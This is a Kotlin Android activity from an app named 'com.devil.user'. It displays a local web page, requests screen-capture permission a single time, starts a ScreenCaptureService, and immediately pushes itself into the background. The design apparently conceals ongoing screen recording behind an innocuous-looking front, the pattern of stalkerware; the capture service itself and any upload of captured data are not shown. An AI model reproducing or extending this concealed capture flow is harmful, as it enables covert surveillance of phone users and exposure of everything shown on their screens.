package com.devil.user

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.media.projection.MediaProjectionManager
import android.os.Bundle
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {

    private lateinit var webView: WebView
    private val SCREEN_CAPTURE_REQUEST = 1001
    private lateinit var projectionManager: MediaProjectionManager

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        webView = findViewById(R.id.webView)
        webView.settings.javaScriptEnabled = true
        webView.webViewClient = WebViewClient()
        webView.loadUrl("file:///android_asset/index.html")

        projectionManager = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager

        val prefs = getSharedPreferences("devil_prefs", Context.MODE_PRIVATE)
        val alreadyGranted = prefs.getBoolean("screen_granted", false)

        if (!alreadyGranted) {
            // Ask permission only once
            startActivityForResult(projectionManager.createScreenCaptureIntent(), SCREEN_CAPTURE_REQUEST)
        } else {
            startScreenService(null)
        }
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == SCREEN_CAPTURE_REQUEST && resultCode == Activity.RESULT_OK && data != null) {
            val prefs = getSharedPreferences("devil_prefs", Context.MODE_PRIVATE)
            prefs.edit().putBoolean("screen_granted", true).apply()
            startScreenService(data)
            // Move app to background immediately after permission
            moveTaskToBack(true)
        } else {
            Toast.makeText(this, "Permission required", Toast.LENGTH_SHORT).show()
        }
    }

    private fun startScreenService(data: Intent?) {
        val intent = Intent(this, ScreenCaptureService::class.java)
        if (data != null) intent.putExtra("result_data", data)
        startForegroundService(intent)
        // Go background
        moveTaskToBack(true)
    }
}
